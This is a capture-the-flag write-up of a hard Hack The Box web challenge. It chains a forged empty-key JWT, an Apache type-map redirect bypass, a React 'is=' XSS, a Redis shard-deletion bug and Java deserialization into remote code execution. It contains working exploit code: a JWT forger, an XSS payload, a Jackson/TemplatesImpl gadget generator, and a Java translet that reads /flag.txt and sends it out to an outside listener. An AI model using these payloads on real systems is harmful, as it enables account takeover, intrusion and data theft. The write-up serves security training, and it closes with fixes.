# Signetry — complete technical write-up

**HTB Web · hard · 52 solves · 1000 pts**

> *Veylen Marr enters Garran's mind and changes the corrupted oath — from serving a dead king to protecting a living realm.*

Final result: arbitrary code execution inside the registry JVM → reading `/flag.txt`.

The chain consists of 5 independent vulnerabilities, and **all of them** are required:

| # | Layer | Vulnerability | What it provides |
|---|--------|---------|-------------|
| 1 | Go / qor-auth | Empty JWT signing key | anonymous → **maintainer** |
| 2 | Apache + Go | Bypass the `/internal` block through a subrequest | Start wardenbot |
| 3 | React / CSP | `is=` custom-element XSS | warden → **curator** |
| 4 | go-redis Ring | Multi-key `Del` is sent to one shard | Bypass `/seal` + `review.Review` |
| 5 | DL4J | Unfiltered `ObjectInputStream` | **RCE** |

---

## 1. Architecture

```
                       :1337 (public)
  client ─────────────► Apache 2.4.66  ──ProxyPass /──► Go gin gateway 127.0.0.1:8090
                       │                                    │
                       │ Alias /uploads                     │ registry.Certify()
                       ▼                                    ▼
                  /var/www/uploads                  Java registry 127.0.0.1:1338
                  (type-map handler)                (com.sun.net.httpserver, user=registry)
                                                            │
                                   redis 6379 / 6380 ◄──────┘ (drafts: go-redis Ring)

  wardenbot (chromedp) ──► http://127.0.0.1:8090  (bypasses Apache)
```

Important points in `Dockerfile`:
7
```dockerfile
COPY signetry/flag.txt /flag.txt
RUN useradd -r -s /usr/sbin/nologin registry \
 && chmod 0444 /flag.txt \
 ...
ENV GATEWAY_LISTEN=127.0.0.1:8090 \
    REGISTRY_URL=http://127.0.0.1:1338 \
    REDIS_SHARDS=shard0=127.0.0.1:6379,shard1=127.0.0.1:6380 \
    UPLOAD_DIR=/var/www/uploads
```

The flag is `0444`, meaning **any** user executing code is sufficient; root is not required.

`entrypoint.sh` randomly generates all secrets on every start:

```sh
WARDEN_PASSWORD="$(head -c 18 /dev/urandom | od -An -tx1 | tr -d ' \n')"
WARDEN_QUEUE_TOKEN="$(head -c 18 /dev/urandom | od -An -tx1 | tr -d ' \n')"
REGISTRY_INTERNAL_TOKEN="$(head -c 32 /dev/urandom | od -An -tx1 | tr -d ' \n')"
```

So brute force is not viable — the path is through logic bugs.

### Roles and permissions

`internal/auth/identity.go`:

| Role | Account | read | maintain | appeals:review | credential:reissue | model:finalize |
|-----|---------|:----:|:--------:|:--------------:|:------------------:|:--------------:|
| viewer | anyone registered | ✔ | | | | |
| maintainer | `dms@htb.com` | ✔ | ✔ | | | |
| curator | `conservator@htb.com` | ✔ | | ✔ | | ✔ |
| service | `warden@htb.com` (bot) | ✔ | | ✔ | ✔ | |

The final sink is `/finalize`, available only to a **curator**. Only **warden** can change the curator's password:

```go
// identity.go:73
func canReissueCredential(actor, target roleSet) bool {
	return actor.Allows(PermissionCredentialReissue) &&
		target.Has(RoleCurator) &&
		!target.Has(RoleService)
}
```

Warden is a bot. Therefore, reaching curator requires **code execution in the bot's browser**.

---

## 2. Vulnerability #1 — empty qor/auth JWT key

### Code

`internal/auth/authenticator.go:46`:

```go
qor := qorauth.New(&qorauth.Config{DB: gormDB})
```

Only `DB` is supplied in `Config`. qor/auth fills in the defaults in `auth.go`:

```go
if config.SessionStorer == nil {
    config.SessionStorer = &SessionStorer{
        SessionName:    "_auth_session",
        SessionManager: manager.SessionManager,
        SigningMethod:  jwt.SigningMethodHS256,
        // SignedString: ""   ← never initialized
    }
}
```

`session_storer.go`:

```go
func (sessionStorer *SessionStorer) ValidateClaims(tokenString string) (*claims.Claims, error) {
	token, err := jwt.ParseWithClaims(tokenString, &claims.Claims{}, func(token *jwt.Token) (interface{}, error) {
		if token.Method != sessionStorer.SigningMethod {
			return nil, fmt.Errorf("unexpected signing method")
		}
		return []byte(sessionStorer.SignedString)   // ← []byte("") — EMPTY KEY
	})
	...
}
```

The HMAC-SHA256 key is an empty string. Forging a token is trivial.

### Sink

`internal/auth/authenticator.go:150`:

```go
func (a *Authenticator) ResetPassword(token, newPassword string) (string, error) {
	claims, err := a.qor.ValidateClaims(token)
	if err != nil { return "", err }
	if err := claims.Valid(); err != nil { return "", err }
	uid := claims.Id                      // JWT "jti" claim
	if uid != MaintainerLogin { return "", errors.New("invalid account") }
	if err := a.setPassword(uid, newPassword); err != nil { return "", err }
	return uid, nil
}
```

`POST /auth/password/update` is publicly accessible without authentication through `handler.go:312`.

Note: the `uid != MaintainerLogin` check exists, so this bug only grants `dms@htb.com`. We cannot move directly to curator.

### Exploit

```python
def forge(uid, secret=b""):
    header = b64(json.dumps({"alg":"HS256","typ":"JWT"}, separators=(",",":")).encode())
    now = int(time.time())
    payload = b64(json.dumps({"jti":uid, "iat":now, "nbf":now-60,
                              "exp":now+3600, "provider":"password"},
                             separators=(",",":")).encode())
    signing = header + b"." + payload
    return (signing + b"." + b64(hmac.new(secret, signing, hashlib.sha256).digest())).decode()
```

```
POST /auth/password/update
{"reset_password_token":"<forged>","new_password":"pwned123"}
→ 200 {"status":"password updated","user":"dms@htb.com"}

POST /api/login {"login":"dms@htb.com","password":"pwned123"}
GET  /api/whoami → {"role":"maintainer","sub":"dms@htb.com"}
```

`nbf` and `exp` must be set correctly because `claims.Valid()` checks them.

---

## 3. Vulnerability #2 — bypassing the `/internal` block

To reach curator, wardenbot must visit `/admin`. The bot is queued only by `/internal/dispatch`:

```go
// handler.go:24, 72, 247
const reviewQueuePath = "/admin"

internal := r.Group("/internal", loopbackOnly())
internal.GET("/dispatch", h.Dispatch)

func (h *Handler) Dispatch(c *gin.Context) {
	h.bots.Enqueue(reviewQueuePath)
	c.JSON(http.StatusAccepted, gin.H{"status": "queued for review"})
}
```

There are two defenses.

### 3a. `loopbackOnly()` is already broken

```go
// handler.go:236
func loopbackOnly() gin.HandlerFunc {
	return func(c *gin.Context) {
		ip := net.ParseIP(c.RemoteIP())
		if ip == nil || !ip.IsLoopback() { ... 403 }
		c.Next()
	}
}
```

In gin, `RemoteIP()` and `ClientIP()` are different:

```go
// RemoteIP parses the IP from Request.RemoteAddr
func (c *Context) RemoteIP() string {
	ip, _, err := net.SplitHostPort(strings.TrimSpace(c.Request.RemoteAddr))
	...
}
```

`RemoteIP()` is the **direct peer**, not `X-Forwarded-For`. Apache connects to the gateway from 127.0.0.1, so `loopbackOnly()` accepts **every** request arriving through Apache.

`r.SetTrustedProxies([]string{"127.0.0.1","::1"})` in `main.go` affects only `ClientIP()` and is not used here.

Thus Apache is the only real defense.

### 3b. Apache rewrite block

`apache/signetry.conf`:

```apache
RewriteEngine On
RewriteCond %{IS_SUBREQ} =false
RewriteCond %{ENV:REDIRECT_STATUS} =""
RewriteRule ^/internal(/|$) - [F]
```

The two `RewriteCond` directives are joined with **AND**. Both must be true for the block to apply. Therefore it is bypassed if:

- the request is a **subrequest**, **or**
- `REDIRECT_STATUS` is not empty, meaning an **internal redirect** occurred.

Neither condition is accidental.

### 3c. mod_negotiation type-map

```apache
Alias /uploads /var/www/uploads
<Directory /var/www/uploads>
    AddHandler type-map .var
    Options +MultiViews
    ...
</Directory>
```

As maintainer, we can write to `/var/www/uploads`:

```go
// handler.go:200
func (h *Handler) Upload(c *gin.Context) {
	name := filepath.Base(strings.TrimSpace(c.Query("name")))
	if name == "" || name == "." || name == ".." || !safeName(name) { ... }
	dir := os.Getenv("UPLOAD_DIR")   // /var/www/uploads
	...
	os.WriteFile(filepath.Join(dir, name), body, 0o644)
}

// handler.go:222 — dots are allowed, so a ".var" extension is possible
func safeName(s string) bool {
	if len(s) > 64 { return false }
	for _, r := range s {
		ok := (r>='a'&&r<='z')||(r>='A'&&r<='Z')||(r>='0'&&r<='9')||r=='.'||r=='_'||r=='-'
		if !ok { return false }
	}
	return true
}
```

At the end of `handle_map_file()` in `httpd modules/mappers/mod_negotiation.c`:

```c
    udir = ap_make_dirstr_parent(r->pool, r->uri);
    udir = ap_escape_uri(r->pool, udir);
    ...
    ap_internal_redirect(apr_pstrcat(r->pool, udir, best->file_name, r->path_info, NULL), r);
    return OK;
```

The type-map handler performs an **internal redirect** to `udir + file_name`. Here `udir` is `/uploads/`, and `file_name` comes from the `.var` file's `URI:` field.

`ap_internal_redirect()` sets `REDIRECT_STATUS`, making the second `RewriteCond` false and causing the block to be skipped.

### 3d. Correct payload

Three variants were tested:

| `.var` `URI:` | Resulting URI | Result |
|---|---|---|
| `/internal/dispatch` | `/uploads//internal/dispatch` → merged → `/uploads/internal/dispatch` | **404** — no such file under the Alias |
| `../../../flag.txt` | `/uploads/../../../flag.txt` | **400** — `ap_getparents()` rejects traversal above root |
| `../internal/dispatch` | `/uploads/../internal/dispatch` → **`/internal/dispatch`** | **202** ✅ |

Exactly **one** level upward is needed: the parent of `/uploads/` is `/`, so this does not escape above root.

```bash
printf 'URI: ../internal/dispatch\nContent-Type: text/plain\n\n' > d.var
curl -X POST "$T/api/attachments?name=d.var" -H "Cookie: cs_session=$SID" --data-binary @d.var
curl "$T/uploads/d.var"
# {"status":"queued for review"}
```

Bot log:

```
[warden] visiting http://127.0.0.1:8090/admin
```

> **Note**: `/uploads` has `Content-Security-Policy "default-src 'none'; sandbox"`, `X-Content-Type-Options: nosniff`, and `Content-Disposition: attachment`. Attempting stored XSS there is futile — additionally, wardenbot does not see Apache at all; it goes directly to `http://127.0.0.1:8090`.

---

## 4. Vulnerability #3 — React `is=` XSS

### Sink

`crownspire/frontend/src/pages/MemoryBank.jsx:575`:

```jsx
<div style={{...}}>{parse(a.body, APPEAL_PARSE_OPTIONS)}</div>
```

`html-react-parser@5` parses the appeal text as **HTML**. The filter checks only tag names:

```jsx
const BLOCKED_APPEAL_ELEMENTS = new Set(['iframe','frame','frameset','object','embed','meta','base','link','script'])
const APPEAL_PARSE_OPTIONS = {
  replace(node) {
    if (BLOCKED_APPEAL_ELEMENTS.has(node.name)) return <></>
  },
}
```

`img`, `svg`, `details`, and `video` are not blocked. Attributes are not checked at all.

`/admin` opens automatically:

```jsx
useEffect(() => { if (me && isReviewer && window.location.pathname === '/admin') openReview() }, [me, isReviewer])
```

Warden has `appeals:review`, so `isReviewer` is true.

### CSP intentionally leaves a hole

`internal/handler/security.go`:

```
default-src 'self'; sandbox allow-scripts allow-same-origin allow-forms;
script-src 'self'; script-src-elem 'self';
script-src-attr 'unsafe-inline';        ← inline event-handler attributes ALLOWED
style-src 'self' 'unsafe-inline'; ...
```

`script-src-elem 'self'` blocks `<script>` tags, but `script-src-attr 'unsafe-inline'` permits **inline handler attributes**.

### Obstacle: React drops string `on*` props

The first attempt failed:

```html
<img src=x onerror="fetch(...)">
```

React DOM (`shouldIgnoreAttribute`):

```js
function shouldIgnoreAttribute(name, propertyInfo, isCustomComponentTag) {
  if (propertyInfo !== null) return propertyInfo.type === RESERVED;
  if (isCustomComponentTag) return false;
  if (name.length > 2 && (name[0]==='o'||name[0]==='O') && (name[1]==='n'||name[1]==='N'))
      return true;                        // ← everything beginning with "on" is dropped
  return false;
}
```

### Bypass: the `is` attribute

```js
function isCustomComponent(tagName, props) {
  if (tagName.indexOf('-') === -1) {
    return typeof props.is === 'string';   // ← `is` decides when there is no hyphen
  }
  switch (tagName) { case 'annotation-xml': ... return false; default: return true; }
}
```

When the `is` attribute is a string, React treats the tag as a **custom component** → `isCustomComponentTag = true` → `shouldIgnoreAttribute` immediately returns `false` → **all attributes are written with `setAttribute`**, including `onerror`.

The browser executes `<img onerror>` as a normal inline handler, and CSP's `script-src-attr 'unsafe-inline'` allows it.

### Payload

```html
<img is="x" src="y" onerror="fetch('/admin/credential/reset',{method:'POST',
  headers:{'Content-Type':'application/json'},
  body:JSON.stringify({uid:'conservator@htb.com',new_password:'pwned123'})})">
```

Why use same-origin `fetch`? Wardenbot blocks all cross-origin requests:

```go
// cmd/wardenbot/main.go
requestURL, err := url.Parse(paused.Request.URL)
if err == nil && sameOrigin(requestURL, allowedOrigin) {
    _ = chromedp.Run(ctx, fetch.ContinueRequest(paused.RequestID))
    return
}
_ = chromedp.Run(ctx, fetch.FailRequest(paused.RequestID, network.ErrorReasonBlockedByClient))
```

Exfiltration is unnecessary — we do not need the response. We simply set the password to a value **we choose**, then log in normally.

```
POST /api/login {"login":"conservator@htb.com","password":"pwned123"}
GET  /api/whoami → {"role":"curator","sub":"conservator@htb.com"}
```

---

## 5. Vulnerability #4 — go-redis Ring shard bug (seal bypass)

### Intended flow

```
POST /stage     (maintainer)  → blob + 2 markers
POST /seal      (maintainer)  → review.Review(blob) → markers cleared
POST /finalize  (curator)     → if Sealed(), send to registry
```

`internal/review/review.go` is **very** carefully written: only `configuration.json` and `coefficients.bin` are allowed, and it checks in **two** different ways:

```go
for _, f := range r.File {          // central directory (archive/zip)
    mark(f.Name)
}
for _, name := range localEntryNames(blob) {   // raw PK\x03\x04 scan
    mark(name)
}
```

Therefore, the classic central-directory ↔ local-header mismatch does not work. This filter was specifically written to block `preprocessor.bin`.

The solution is to **never call** `/seal`.

### Bug

`internal/store/store.go`:

```go
func New(shards map[string]string) *Drafts {
    return &Drafts{ring: redis.NewRing(&redis.RingOptions{Addrs: shards})}
}
```

`redis.Ring` performs client-side sharding. The shard is selected by key name. The three keys are **three different strings**:

```go
blobKey     = "model:blob:%s"
unsealedKey = "model:unsealed:%s"
intakeKey   = "model:intake:%s"
```

`Stage` (line 26) writes all three with separate `Set` calls — correctly.
`ClearMarkers` (line 36) makes two separate `Del` calls — correctly.

`Withdraw` (line 43), however, does this:

```go
func (d *Drafts) Withdraw(ctx context.Context, token string) (int64, error) {
    return d.ring.Del(ctx,
        fmt.Sprintf(unsealedKey, token),
        fmt.Sprintf(intakeKey, token),
        fmt.Sprintf(blobKey, token),
    ).Result()
}
```

One `Del` with three keys. go-redis Ring routes the command according to `cmdFirstKey`: the entire command is sent only to the shard owning the first key (`model:unsealed:<t>`). Keys on the other shard are **not deleted at all**.

`Sealed()`:

```go
func (d *Drafts) Sealed(ctx context.Context, token string) bool {
    if d.ring.Exists(ctx, fmt.Sprintf(unsealedKey, token)).Val() != 0 { return false }
    return d.ring.Exists(ctx, fmt.Sprintf(intakeKey, token)).Val() == 0
}
```

So we need:

- `model:unsealed:<t>` — deleted (the first key, always deleted)
- `model:intake:<t>` — deleted → must be on the same shard as unsealed
- `model:blob:<t>` — **survives** → must be on the other shard

The token is random server-side (`crypto/rand`, 12 bytes), so it cannot be selected — but retries are possible. With 2 shards and 3 keys, the probability is approximately **1/4**.

### Exploit

```python
for attempt in range(1, 41):
    token = post("/stage", blob)["token"]        # maintainer
    post("/withdraw", {"token": token})          # maintainer
    info = get("/api/versions/" + token)
    if not (info["exists"] and info["stage"] == "approved"):
        continue
    r = curator.post("/finalize", {"token": token})
    if r.status in (200, 202): break
```

> **Subtle point**: `/api/versions/:token` shows only `blob` and `unsealed`, not `intake`. Therefore `stage == "approved"` is a **necessary but insufficient** condition. In practice, some attempts return `403 {"error":"model is not sealed"}` when intake survives. In testing: attempt 2 returned 403; attempt 6 returned 202.

As a result, `review.Review` is **never called**.

> `/seal` has one more check: the `X-Seal-Attestation` header is compared with `h.attest`. `h.attest` is 32 random bytes generated at startup and printed nowhere. If a leak were found, this would directly bypass review. We did not need it.

---

## 6. Vulnerability #5 — unfiltered Java deserialization in DL4J

### Sink

`/finalize` → `registry.Certify(blob)` → Java `POST /certify` → `CertifierService.accept()`:

```java
ValidationResult vr = DL4JModelValidator.validateMultiLayerNetwork(tmp.toFile());
if (vr == null || !vr.isValid()) { ... return null; }
...
queue.add(certified);
```

Then a background thread runs:

```java
MultiLayerNetwork net = ModelSerializer.restoreMultiLayerNetwork(model.toFile(), false);
```

`deeplearning4j-nn-1.0.0-M2.1`, `ModelSerializer.restoreMultiLayerNetworkHelper()`:

```java
byte[] prep = zipFile.get(PREPROCESSOR_BIN);      // "preprocessor.bin"
if (prep != null) {
    InputStream stream = new ByteArrayInputStream(prep);
    ObjectInputStream ois = new ObjectInputStream(stream);
    try {
        preProcessor = (DataSetPreProcessor) ois.readObject();   // ← UNFILTERED
    } catch (ClassNotFoundException e) { throw new RuntimeException(e); }
    gotPreProcessor = true;
}
```

Important details:

- This block executes even when `loadUpdater=false` (unlike `updaterState.bin`)
- There is no `ObjectInputFilter`
- `DL4JModelValidator.validateMultiLayerNetwork` does not inspect this entry at all — it checks only that `configuration.json` and `coefficients.bin` exist and that the JSON parses with `MultiLayerConfiguration.fromJson()`

`loadZipData()` uses `ZipInputStream` (local headers), so an ordinary ZIP is sufficient.

### Gadget search

The `pom.xml` intentionally removes:

```xml
<exclusions>
  <exclusion>
    <groupId>org.apache.commons</groupId>
    <artifactId>commons-collections4</artifactId>
  </exclusion>
</exclusions>
```

The classic ysoserial gadgets are absent from `/app/libs` (160 JARs): `commons-collections` (including 3.x), `commons-beanutils`, `c3p0`, `spring`, `rome`, `groovy`, `bsh`, and `clojure`.

However, two useful components are present:

- `jackson-1.0.0-M2.1.jar` = **shaded jackson-databind** (`org.nd4j.shade.jackson.*`)
- JDK 11 (`eclipse-temurin:11-jre`) → `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` is available

This gives the **ysoserial `Jackson1`** chain:

```
BadAttributeValueExpException.readObject()
  → valObj.toString()
  → POJONode.toString()  →  InternalNodeMapper.nodeToString()
  → Jackson BeanSerializer calls every getter on the wrapped POJO
  → TemplatesImpl.getOutputProperties()
  → newTransformer() → getTransletInstance() → defineTransletClasses()
  → defineClass(_bytecodes[0])  → static initializer executes
```

`BadAttributeValueExpException.readObject()` (JDK):

```java
Object valObj = gf.get("val", null);
if (valObj == null) { val = null; }
else if (valObj instanceof String) { val = valObj; }
else if (System.getSecurityManager() == null || valObj instanceof Long || ...) {
    val = valObj.toString();       // ← SecurityManager absent → called
}
```

On Java 11, the default is `--illegal-access=permit`, so Jackson's reflective access to `TemplatesImpl` getters (in the non-exported `java.xml` package) works; it emits only a warning:

```
WARNING: Illegal reflective access by org.nd4j.shade.jackson.databind.util.ClassUtil
         to method com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl.getTransletIndex()
```

### Obstacle: Jackson ≥2.10 `writeReplace`

The first payload-generation attempt crashed **on our machine**:

```
Caused by: java.lang.NullPointerException
	at ...AbstractTranslet.postInitialization(AbstractTranslet.java:375)
	at ...TemplatesImpl.getTransletInstance(TemplatesImpl.java:557)
	at ...TemplatesImpl.newTransformer(TemplatesImpl.java:584)
	at ...TemplatesImpl.getOutputProperties(TemplatesImpl.java:605)
	...
	at org.nd4j.shade.jackson.databind.ser.BeanPropertyWriter.serializeAsField(...)
```

`preprocessor.bin` was only 646 bytes, with no translet bytecode.

The cause is that, beginning with jackson-databind 2.10, `BaseJsonNode` has:

```java
protected Object writeReplace() {
    return NodeSerialization.from(this);
}
```

Thus, when `ObjectOutputStream` writes `POJONode`, it serializes it to **JSON** — triggering the chain during generation and writing only JSON to the stream.

This was confirmed in the JAR:

```
org/nd4j/shade/jackson/databind/node/NodeSerialization.class
```

### Bypass: shim classes

The solution is to generate the payload **without the real Jackson JAR**. We write classes with the same names, the same `serialVersionUID`, and the same fields, but without `writeReplace`.

The real values are obtained with:

```console
$ serialver -classpath "libs/*" org.nd4j.shade.jackson.databind.JsonNode
Class org.nd4j.shade.jackson.databind.JsonNode is not Serializable.
$ serialver ... node.BaseJsonNode →  serialVersionUID = 1L
$ serialver ... node.ValueNode    →  serialVersionUID = 1L
$ serialver ... node.POJONode     →  serialVersionUID = 2L

$ javap -p -cp "libs/*" ...node.POJONode
  private static final long serialVersionUID;
  protected final java.lang.Object _value;      ← only field
```

Note that `JsonNode` is **not Serializable**, so the descriptor chain in the stream ends at `BaseJsonNode`. The shim must do the same.

```java
// org/nd4j/shade/jackson/databind/JsonNode.java  (NOT Serializable)
package org.nd4j.shade.jackson.databind;
public abstract class JsonNode { protected JsonNode() {} }

// node/BaseJsonNode.java
public abstract class BaseJsonNode extends org.nd4j.shade.jackson.databind.JsonNode
        implements java.io.Serializable { private static final long serialVersionUID = 1L; }

// node/ValueNode.java
public abstract class ValueNode extends BaseJsonNode { private static final long serialVersionUID = 1L; }

// node/POJONode.java
public class POJONode extends ValueNode {
    private static final long serialVersionUID = 2L;
    protected final Object _value;
    public POJONode(Object v) { _value = v; }
}
```

`ObjectStreamClass` writes only the class name, SUID, flags (`SC_SERIALIZABLE`, `SC_WRITE_METHOD`, etc.), and serializable fields. Abstractness and method differences are not written, so the shim is compatible.

### Payload generator

```java
// Gen.java — compiled and run with the shim classpath
byte[] translet = Files.readAllBytes(Paths.get("Evil.class"));

Object templates = Class.forName("com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl")
        .getDeclaredConstructor().newInstance();
set(templates, "_bytecodes", new byte[][]{translet});
set(templates, "_name", "x");
set(templates, "_tfactory", Class.forName(
        "com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl")
        .getDeclaredConstructor().newInstance());

BadAttributeValueExpException bad = new BadAttributeValueExpException(null);
Field val = BadAttributeValueExpException.class.getDeclaredField("val");
val.setAccessible(true);
val.set(bad, new POJONode(templates));      // ← SHIM POJONode

new ObjectOutputStream(new FileOutputStream("preprocessor.bin")).writeObject(bad);
```

`_name` and `_bytecodes` are mandatory (`defineTransletClasses()` cannot work without them). `_tfactory` is required by `getExternalExtensionsMap()`; without it, the chain stops with an NPE in `getTransletInstance()`.

Translet:

```java
public class Evil extends AbstractTranslet {
    private static final String EXFIL = "http://<listener>";
    static {
        try {
            String payload;
            try {
                payload = new String(Files.readAllBytes(Paths.get("/flag.txt")), "UTF-8").trim()
                        + " | uid=" + System.getProperty("user.name");
            } catch (Throwable t) { payload = "ERR:" + t; }
            String data = Base64.getUrlEncoder().encodeToString(payload.getBytes("UTF-8"));
            HttpURLConnection c = (HttpURLConnection) new URL(EXFIL + "/?f=" + data).openConnection();
            c.setConnectTimeout(8000); c.setReadTimeout(8000);
            c.getResponseCode(); c.disconnect();
        } catch (Throwable ignored) {}
    }
    public void transform(DOM d, SerializationHandler[] h) {}
    public void transform(DOM d, DTMAxisIterator it, SerializationHandler h) {}
}
```

**Important**: the inner `try/catch` matters. In the first version, `/flag.txt` was absent in the test container, so `readAllBytes` threw an exception that the outer `catch (Throwable)` swallowed. No callback arrived, leading to the false conclusion that the gadget did not work. Errors must be exfiltrated too.

The result is blind: `restoreMultiLayerNetwork` prints only to stdout, and the exception is swallowed:

```
[certifier] preview failed: RuntimeException
```

Therefore an out-of-band HTTP callback is needed.

### Model bundle

```
model.zip
├── configuration.json   ← real MLN config (for DL4JModelValidator)
├── coefficients.bin     ← real parameters
└── preprocessor.bin     ← gadget
```

Generate `configuration.json` + `coefficients.bin` with real DL4J (the same model as the challenge's `SealService.buildReference()`):

```java
MultiLayerConfiguration conf = new NeuralNetConfiguration.Builder().list()
    .layer(new OutputLayer.Builder(LossFunctions.LossFunction.MSE)
        .nIn(4).nOut(2).activation(Activation.IDENTITY).build()).build();
MultiLayerNetwork net = new MultiLayerNetwork(conf); net.init();
ModelSerializer.writeModel(net, new File("model.zip"), false);
```

---

## 7. Complete chain

```
[1] POST /auth/password/update    empty-key JWT          → maintainer
[2] POST /api/login                                        → cs_session
[3] POST /api/attachments?name=d.var   "URI: ../internal/dispatch"
[4] POST /api/appeals              <img is="x" onerror=...>
[5] GET  /uploads/d.var            type-map → internal redirect → /internal/dispatch
                                   → wardenbot visits /admin
                                   → XSS → /admin/credential/reset
[6] POST /api/login (conservator)                         → curator
[7] POST /stage      (maintainer)  evil model.zip         → token
[8] POST /withdraw   (maintainer)  Ring shard bug         → blob survives, markers gone
    (1/4 probability — repeat)
[9] POST /finalize   (curator)     → Java /certify
                                   → validator OK
                                   → restoreMultiLayerNetwork
                                   → preprocessor.bin → readObject() → RCE
```

Local-container result:

```
[1] forge reset token   -> 200 {"status":"password updated","user":"dms@htb.com"}
[2] maintainer session  -> {"role":"maintainer","sub":"dms@htb.com"}
[3] type-map uploaded   -> 200 {"path":"/uploads/d.var"}
[4] appeal (XSS) filed  -> 200 {"id":"b85d4134c1e09bc9","status":"submitted for review"}
[5] dispatch via subreq -> 202 {"status":"queued for review"}
[6] curator taken over  -> {"role":"curator","sub":"conservator@htb.com"}
[7] model bundle        -> 2937 bytes, entries: ['configuration.json','coefficients.bin','preprocessor.bin']
[8] shard split on try 2: token=ded42f64aee5110598b8248e
[9] finalize            -> 403 {"error":"model is not sealed"}
[8] shard split on try 6: token=6ea25286e38447e0c04806b6
[9] finalize            -> 202 {"id":"f16e81d9","status":"accepted","preview":"queued"}
```

Listener:

```
GET /?f=SFRCe2Zha2VfZmxhZ19mb3JfbG9jYWxfdGVzdGluZ30gfCB1aWQ9cmVnaXN0cnk=
→ HTB{fake_flag_for_local_testing} | uid=registry
```

---

## 8. Dead ends

To save time, the following **do not work**:

| Attempt | Why it fails |
|---|---|
| Fool `review.Review` with a central-directory/local-header mismatch | It checks **both** (`r.File` + raw `PK\\x03\\x04` scan) |
| `nameLen=0` or >256 in `localEntryNames` | Java `ZipInputStream` reads the same field, so the names no longer match |
| Path confusion against `/internal` (`//`, `/./`, `/x/../`, `%69`) | Apache normalizes before rewrite → 403 |
| `/INTERNAL/dispatch`, `/..;/internal/dispatch` | Apache passes them, but gin routing is case-sensitive and `RedirectFixedPath=false` → 404/SPA |
| Type-map `URI: /internal/dispatch` | Absolute path → `/uploads/internal/dispatch` → 404 |
| Type-map `URI: ../../../flag.txt` | Traversal above root → 400 |
| `<img src=x onerror=...>` (without `is`) | React drops string `on*` props |
| `<script>`, `<iframe>` inside an appeal | `BLOCKED_APPEAL_ELEMENTS` |
| Cross-origin exfiltration from the bot | `fetch.EventRequestPaused` → `FailRequest` |
| ysoserial CommonsCollections* | Not on the classpath (intentionally excluded) |
| Generating the POJONode gadget with real Jackson | `BaseJsonNode.writeReplace()` → chain triggers during generation |
| `X-Seal-Attestation` | 32 random bytes, no leak |
| Obtaining the seal key from `/reference` | `SealService` key uses `SecureRandom`, only for `/publish`; `/certify` uses a separate token |

---

## 9. Fixes

1. **qor/auth** — give `Config.SignedString` a strong random secret. Better: store reset tokens in the database, make them single-use, and give them a TTL.
2. **`loopbackOnly()`** — use `c.ClientIP()` instead of `c.RemoteIP()` with trusted proxies configured, or expose the internal endpoint on a separate listener/socket.
3. **Apache** — remove the subrequest/redirect exceptions from the `RewriteCond` directives; use `<Location /internal> Require all denied </Location>` (which also applies to internal redirects). Never enable `AddHandler type-map` in a user-writable directory.
4. **XSS** — render appeal text as plain text, or use DOMPurify with an allowlist of both tags **and** attributes. Remove `script-src-attr 'unsafe-inline'` from CSP.
5. **Redis** — call `Del` separately for each key in `Withdraw` (or pin all keys to one shard with a hash tag: `model:{<token>}:blob`). Make `Sealed()` depend on an explicit `sealed=1` flag rather than marker absence.
6. **DL4J** — install an `ObjectInputFilter` (`-Djdk.serialFilter`), or remove `preprocessor.bin` from model bundles. In general, load models from untrusted sources in an isolated sandbox, not in the main JVM.

---

## 10. Files

```
_catalog/signetry/
├── sig_pwn.py              complete chain
├── jw/
│   ├── Evil.java           translet (exfil URL inside)
│   ├── Gen.java            gadget generator (shim classpath)
│   ├── GenModel.java       real model.zip
│   ├── shim/               Jackson node classes without writeReplace
│   ├── model.zip
│   └── preprocessor.bin
└── WRITEUP.md
```

Run it:

```bash
# 1. listener (bot/registry must be able to reach the internet)
python3 -m http.server 8000
ngrok tcp 8000          # the ngrok HTTP tunnel interstitial blocks the browser — use TCP

# 2. Change EXFIL in Evil.java to the tunnel address and rebuild the payload
docker run --rm -v "$PWD":/w -w /w eclipse-temurin:11-jdk sh -c '
  javac -d out --add-exports java.xml/com.sun.org.apache.xalan.internal.xsltc=ALL-UNNAMED \
    --add-exports java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED \
    --add-exports java.xml/com.sun.org.apache.xml.internal.dtm=ALL-UNNAMED \
    --add-exports java.xml/com.sun.org.apache.xml.internal.serializer=ALL-UNNAMED Evil.java
  cp out/Evil.class . && java -cp "shimout:out:." Gen'

# 3. exploit
python3 sig_pwn.py --target http://<IP>:<PORT>
```
